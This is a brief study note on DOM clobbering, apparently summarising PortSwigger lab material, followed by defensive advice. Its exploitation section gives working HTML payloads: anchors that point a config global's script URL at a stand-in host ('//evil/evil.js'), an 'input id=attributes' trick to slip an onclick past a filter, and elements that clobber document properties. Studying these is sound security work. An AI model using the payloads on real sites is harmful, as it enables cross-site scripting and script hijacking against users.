# Note: DOM clobbering (PS)

- **Vuln type / sub-variant**: DOM clobbering - inject HTML (id/name attrs) to overwrite JS globals/object properties with DOM nodes; used when XSS is blocked but HTML is allowed.
- **Target type**: Sites that allow user HTML through a sanitizer that whitelists id/name; code using `window.x || {}` or reading `element.attributes` in a filter.
- **Recon signal**: `var x = window.x || {}` then x.url -> script.src; HTML filter that loops element.attributes; markdown/comment HTML allowed.
- **Root cause**: Named DOM elements become window/document properties; `||` default pattern and attribute-enumeration filters trust those references.
- **Exploitation**:
  - Overwrite a config global: `<a id=someObject><a id=someObject name=url href=//evil/evil.js>` -> someObject.url = attacker script (two same-id anchors form a collection; name clobbers the property).
  - Bypass an HTML filter by clobbering `attributes`: `<form onclick=alert(1)><input id=attributes>Click me` (filter loops the clobbered node, undefined length, skips removal -> onclick survives).
  - Clobber document properties: `<img name=cookie>`, `<img name=body>`, `<form name=document><img name=cookie></form>`.
- **Bypasses**: Works through sanitizers that keep id/name; defeats attribute-blacklist filters.
- **Impact**: XSS where it was otherwise blocked; config/script-URL hijack.
- **Lesson**: Validate that objects are real (attributes is a NamedNodeMap); avoid `global || {}`; use DOMPurify (clobbering-aware). (Labs are EXPERT.)
- **Source**: DOM clobbering, PortSwigger, https://portswigger.net/web-security/dom-based/dom-clobbering, 2026-12-24.
